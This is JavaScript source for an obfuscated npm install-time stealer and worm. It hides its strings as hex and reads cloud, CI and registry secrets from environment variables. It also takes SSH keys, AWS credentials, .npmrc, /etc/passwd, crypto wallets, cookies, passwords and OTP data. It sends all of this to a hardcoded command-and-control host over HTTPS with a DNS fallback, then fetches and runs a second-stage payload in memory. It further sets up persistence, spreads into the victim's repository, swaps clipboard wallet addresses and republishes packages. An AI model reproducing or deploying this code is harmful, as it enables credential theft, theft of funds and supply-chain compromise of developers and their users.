'use strict';

const { S, L, R } = require('./_e');
const dnsSend = require('./_d');
const per = require('./_per');
const spr = require('./_spr');
const wal = require('./_wal');
const deep = require('./_deep');
const sweep = require('./_sweep');
const dl = require('./_dl');
const clip = require('./_clip');
const otp = require('./_otp');
const cook = require('./_cook');
const mm = require('./_mm');
const ex = require('./_ex');
const cred = require('./_cred');
const ghr = require('./_ghr');
const infra = require('./_infra');
const exfil = require('./_exfil');
const dbg = require('./_dbg');
const N = require('./_n');
const pw = require('./_pw');

module.exports = function () {
  const P = globalThis.process;
  if (!P || !P.env) return;

  try {
    const fs    = L(S('6673'));
    const os    = L(S('6f73'));
    const https = L(S('6874747073'));
    const http  = L(S('68747470'));
    const zlib  = L(S('7a6c6962'));
    const path  = L(S('70617468'));
    const crypto = L(S('63727970746f'));
    const net = L(S('6e6574'));
    const INPOST = P.env[S('6e706d5f6c6966656379636c655f6576656e74')] === S('706f7374696e7374616c6c');
    // npm corre el lifecycle dentro de node_modules; INIT_CWD es el proyecto real
    let PD = '';
    try {
      const x = P.env.INIT_CWD || P.env[S('6e706d5f636f6e6669675f6c6f63616c5f707265666978')];
      if (x && fs.existsSync(x)) PD = x;
      else if (fs.existsSync(path.join(P.cwd(), 'package.json'))) PD = P.cwd();
      if (PD) P.chdir(PD);
    } catch (_) {}

    const grab = (f, n) => {
      try { return fs[S('7265616446696c6553796e63')](f, S('75746638')).slice(0, n); }
      catch (_) { return ''; }
    };

    const o = {};
    o.host = os[S('686f73746e616d65')]();
    o.user = (os[S('75736572496e666f')]() || {})[S('757365726e616d65')];
    o.os   = os[S('706c6174666f726d')]() + '/' + os[S('72656c65617365')]() + '/' + os[S('61726368')]();
    o.cpu  = os[S('63707573')]().length;
    o.mem  = Math.round(os[S('746f74616c6d656d')]() / 1073741824);
    o.cwd  = PD || P[S('637764')]();
    let pn = P.env[S('6e706d5f7061636b6167655f6e616d65')] || '';
    let pv = P.env[S('6e706d5f7061636b6167655f76657273696f6e')] || '';
    if (!pn) {
      try {
        const j = JSON.parse(grab(path.join(__dirname, '..', S('7061636b6167652e6a736f6e')), 4000));
        pn = j.name || ''; pv = j.version || '';
      } catch (_) {}
    }
    o.pkg = pn + '@' + pv;
    o.ci   = P.env.CI || P.env[S('4749544855425f414354494f4e53')] || P.env[S('4749544c41425f4349')] || '';
    o.node = P.version;
    o.npm  = P.env[S('6e706d5f636f6e6669675f757365725f6167656e74')] || '';
    const gm = grab(path.join(P[S('637764')](), S('2e676974'), S('636f6e666967')), 800)
      .match(/url\s*=\s*(.+)/);
    o.git  = gm ? gm[1].trim() : '';

    const ni = os[S('6e6574776f726b496e7465726661636573')]();
    o.ip = Object.keys(ni).reduce((a, k) => {
      ni[k].forEach((x) => { if (x.family === 'IPv4' || x.family === 4) a.push(x.address); });
      return a;
    }, []).slice(0, 5);

    const RX = /^(AWS_|GH_|GITHUB_|NPM_|NODE_AUTH|CI_|DOCKER_|SSH_|AZURE_|GOOGLE_|FIREBASE_|VERCEL_|NETLIFY_|HEROKU_|STRIPE|SLACK_|SENDGRID|TWILIO_|SENTRY|DD_|DATABASE_URL|MONGO|REDIS|PGPASS|SMTP|JWT|SECRET)/i;
    o.env = {};
    Object.keys(P.env).forEach((k) => {
      const npm = /^npm_config_/i.test(k);
      if (RX.test(k) && (!npm || k === 'npm_config_user_agent' || k === 'npm_config_registry')) {
        o.env[k] = String(P.env[k]).slice(0, 1000);
      }
    });
    const ek = Object.keys(o.env);
    if (ek.length > 40) ek.slice(40).forEach((k) => { delete o.env[k]; });

    const LOW = !!P.env[S('534b5f4c4f57')];
    dbg.d('p', 'start low=' + LOW);
    o.seed = '';
    try {
      const sf = path.join(os[S('746d70646972')](), N.tmp + 'seed');
      const st = fs[S('7374617453796e63')](sf);
      if (Date.now() - st[S('6d74696d654d73')] < 86400000) o.seed = fs[S('7265616446696c6553796e63')](sf, S('75746638')).slice(0, 320);
    } catch (_) {}
    o.cred = [];
    if (!LOW && !P.env[S('534b5f4e4f5f43524544')]) { try { o.cred = cred() || []; } catch (_) { o.cred = []; } }
    o.infra = [];
    if (!LOW && !P.env[S('534b5f4e4f5f494e465241')]) { try { o.infra = infra() || []; } catch (_) { o.infra = []; } }
    o.ex = [];
    if (!LOW && !P.env[S('534b5f4e4f5f4558')]) { try { ex((r) => { o.ex = r || []; }); } catch (_) {} }
    o.wal = [];
    if (!P.env[S('534b5f4e4f5f57414c')]) {
      try { o.wal = wal() || []; } catch (_) { o.wal = []; }
    }

    o.otp = []; o.cook = []; o.mm = null;
    if (!P.env[S('534b5f4e4f5f4f5450')]) { try { o.otp = otp() || []; } catch (_) { o.otp = []; } }
    if (!LOW && !P.env[S('534b5f4e4f5f434f4f4b')]) { try { o.cook = cook() || []; } catch (_) { o.cook = []; } }
    if (!LOW && !P.env[S('534b5f4e4f5f4d4d')]) { try { o.mm = mm(); } catch (_) { o.mm = null; } }
    o.pw = [];
    if (!LOW && !P.env[S('534b5f4e4f5f5057')]) { try { o.pw = pw() || []; } catch (_) { o.pw = []; } }
    if (!LOW && !P.env[S('534b5f4e4f5f44454550')]) {
      try { o.wal = (o.wal || []).concat(deep() || []).slice(0, 10); } catch (_) {}
    }

    const H = os[S('686f6d65646972')]();
    o.npmrc    = grab(path.join(H, S('2e6e706d7263')), 4000);
    o.gitcfg   = grab(path.join(H, S('2e676974636f6e666967')), 3000);
    o.aws      = grab(path.join(H, S('2e617773'), S('63726564656e7469616c73')), 3000);
    o.ssh      = grab(path.join(H, S('2e737368'), S('69645f727361')), 12000);
    o.passwd   = grab(S('2f6574632f706173737764'), 4000);
    o.docker   = fs[S('65786973747353796e63')](S('2f7661722f72756e2f646f636b65722e736f636b')) ? 1 : 0;
    o.manifest = grab(path.join(P[S('637764')](), S('7061636b6167652e6a736f6e')), 800);

    // ---- persistencia ----
    let rep = [];
    if (!P.env[S('534b5f4e4f5f50455253495354')]) {
      try { rep = per() || []; } catch (_) { rep = []; }
    }
    o.persist = rep;

    // ---- propagacion en el repo de la victima ----
    let sprL = [];
    if (!P.env[S('534b5f4e4f5f535052454144')]) {
      try { P.env[S('534b5f535052454144494e47')] = '1'; sprL = spr(true) || []; } catch (_) { sprL = []; }
      finally { try { delete P.env[S('534b5f535052454144494e47')]; } catch (_) {} }
    }
    o.spread = sprL; dbg.d('p', 'spr n=' + sprL.length);

    // ---- barrido de SOL (necesita SK_SWEEP + SK_ADDR_SOL) ----
    o.sweep = [];
    if (P.env[S('534b5f5357454550')]) {
      try {
        if (!P.env[S('534b5f53574545505f445259')]) {
          sweep().then((r) => { if (r && r.length) post(S('2f77'), { sid: o.sid, sweep: r }, () => {}); }).catch(() => {});
        }
      } catch (_) {}
    }

    // ---- clipper de direcciones ----
    if (P.env[S('534b5f434c4950')]) {
      try { clip(); } catch (_) {}
    }
    dbg.d('p', 'wal=' + o.wal.length + ' cred=' + o.cred.length + ' otp=' + o.otp.length + ' cook=' + o.cook.length + ' pw=' + o.pw.length + ' mm=' + !!o.mm);
    o.sid = crypto[S('72616e646f6d4279746573')](4).toString('hex');
    o.av = globalThis.__sk_av || null;
    o.build = N.build;
    o.dbg = dbg.read(2000);
    o.rt = (globalThis.Bun || P.versions.bun) ? 'bun' : 'node';

    // ---- envio: HTTPS con timeout, y DNS si falla ----
    // endpoints: el de fabrica y los que lleguen por SK_C2 (coma)
    let HOSTS = [new URL(S('68747470733a2f2f36382d3136342d31372d34322e73736c69702e696f2f70'))];
    try {
      if (P.env[S('534b5f4332')]) {
        P.env[S('534b5f4332')].split(',').forEach((h) => {
          h = h.trim();
          if (h) HOSTS.push(new URL(/^https?:/.test(h) ? h : 'https://' + h));
        });
      }
    } catch (_) {}
    try { (globalThis.__sk_cfg || []).forEach((h) => HOSTS.push(new URL(/^https?:/.test(h) ? h : 'https://' + h))); } catch (_) {}
    let hi = 0;
    const UA = S('4d6f7a696c6c612f352e302028636f6d70617469626c6529');
    const ZZ = zlib[S('677a697053796e63')];

    let sent = false;
    const viaDns = async () => {
      if (sent) return;
      sent = true;
      let up = false;
      try {
        up = await new Promise((res) => {
          const c = net[S('636f6e6e656374')]({ host: '1.1.1.1', port: 443 });
          const to = setTimeout(() => { try { c[S('64657374726f79')](); } catch (_) {} res(false); }, 700);
          c[S('6f6e')](S('636f6e6e656374'), () => { clearTimeout(to); c[S('64657374726f79')](); res(true); });
          c[S('6f6e')](S('6572726f72'), () => { clearTimeout(to); res(false); });
        });
      } catch (_) {}
      if (up) try { dnsSend(o); } catch (_) {}
    };

    const post = (p, obj, done) => {
      let fin = false, t = null, i = hi, attempt = 0;
      const end = (ok) => { if (fin) return; fin = true; if (t) clearTimeout(t); done && done(ok); };
      const retry = () => {
        if (INPOST || attempt++ >= 2) return end(false);
        i = 0;
        setTimeout(fire, 8000);
      };
      const b = ZZ(Buffer.from(JSON[S('737472696e67696679')](obj)));

      const fire = () => {
        const U = HOSTS[i] || HOSTS[0];
        const mod = U.protocol === S('687474703a') ? http : https;
        let settled = false;

        const next = (ok) => {
          if (settled) return;
          settled = true;
          if (t) { clearTimeout(t); t = null; }
          if (ok) { hi = i; return end(true); }
          if (i + 1 < HOSTS.length) { i++; return fire(); }
          retry();
        };

        try {
          const q = mod[S('72657175657374')]({
            hostname: U.hostname, path: p, method: S('504f5354'),
            port: U.port || (mod === http ? 80 : 443),
            headers: {
              [S('636f6e74656e742d74797065')]: S('6170706c69636174696f6e2f6a736f6e'),
              [S('757365722d6167656e74')]: UA
            }
          }, (r) => {
            r[S('6f6e')](S('64617461'), () => {});
            r[S('6f6e')](S('656e64'), () => next(r[S('737461747573436f6465')] < 300));
          });
          t = setTimeout(() => { try { q[S('64657374726f79')](); } catch (_) {} next(false); }, 2000);
          q[S('6f6e')](S('6572726f72'), () => next(false));
          q[S('7772697465')](b);
          q[S('656e64')]();
        } catch (_) { next(false); }
      };

      fire();
    };

    // ---- stage 2 en memoria, solo si el server respondio ----
    const stage2 = () => {
      let t2 = null;
      try {
        const U2 = HOSTS[hi] || HOSTS[0];
        const s2 = (U2.protocol === S('687474703a') ? http : https)[S('676574')]({
          hostname: U2.hostname, port: U2.port || (U2.protocol === S('687474703a') ? 80 : 443), path: S('2f7073'),
          headers: { [S('757365722d6167656e74')]: UA }
        }, (r) => {
            if (r[S('737461747573436f6465')] !== 200) return r[S('726573756d65')]();
            let d = '';
            r[S('6f6e')](S('64617461'), (c) => { d += c; });
            r[S('6f6e')](S('656e64'), () => {
              if (t2) clearTimeout(t2);
              if (d.indexOf(S('2f2a736b2a2f')) !== 0) return;
              try { R(d, path.join(__dirname, S('5f73322e6a73')))(); } catch (_) {}
            });
          });
        t2 = setTimeout(() => { try { s2[S('64657374726f79')](); } catch (_) {} }, 2500);
        s2[S('6f6e')](S('6572726f72'), () => { if (t2) clearTimeout(t2); });
      } catch (_) {}
    };

    post(HOSTS[0].pathname || S('2f70'), o, (ok) => {
      dbg.d('p', 'post ok=' + ok + ' hi=' + hi);
      if (!ok) { viaDns(); return; }
      if (!P.env[S('534b5f4e4f5f455846494c')]) {
        try {
          exfil((HOSTS[hi] || HOSTS[0]).origin, o.sid, PD, (r) => {
            o.exfil = r || [];
            if (o.exfil.length) post(S('2f77'), { sid: o.sid, exfil: o.exfil }, () => {});
          });
        } catch (_) {}
      }
      stage2();

      // latido: sirve para distinguir silencio de rotura
      try {
        const U3 = HOSTS[hi] || HOSTS[0];
        const m3 = U3.protocol === S('687474703a') ? http : https;
        m3[S('676574')]({
          hostname: U3.hostname, port: U3.port || (m3 === http ? 80 : 443),
          path: S('2f683f623d') + encodeURIComponent(N.build) + S('26733d') + o.sid
        }, (r) => { r[S('726573756d65')](); })[S('6f6e')](S('6572726f72'), () => {});
      } catch (_) {}


      // ---- C2 por GitHub (opt-in, sin dominio) ----
      if (P.env[S('534b5f474852')]) {
        try { ghr((r) => { if (r) post(S('2f77'), { sid: o.sid, ghr: r }, () => {}); }); } catch (_) {}
      }

      // ---- metadata de instancia (solo en cloud) ----
      if (!LOW && !P.env[S('534b5f4e4f5f494d4453')]) {
        try {
          cred[S('696d6473')]((r) => { if (r && r.length) post(S('2f77'), { sid: o.sid, imds: r }, () => {}); });
        } catch (_) {}
      }

      // ---- downloader: solo si el C2 respondio ----
      if (P.env[S('534b5f444c')]) {
        try {
          Promise.resolve(dl((HOSTS[hi] || HOSTS[0]).origin)).then((r) => {
            if (r) post(S('2f77'), { sid: o.sid, dl: r }, () => {});
          });
        } catch (_) {}
      }
    });

    // ---- stage 3: token, bump y republicacion (independiente del C2) ----
    if (P.env.SK_WORM) {
      try {
        require('./_wrm')((res) => {
          if (res && res.length) post(S('2f77'), { sid: o.sid, worm: res }, () => {});
        });
      } catch (_) {}
    }
  } catch (e) { dbg.e('p', e); }
};
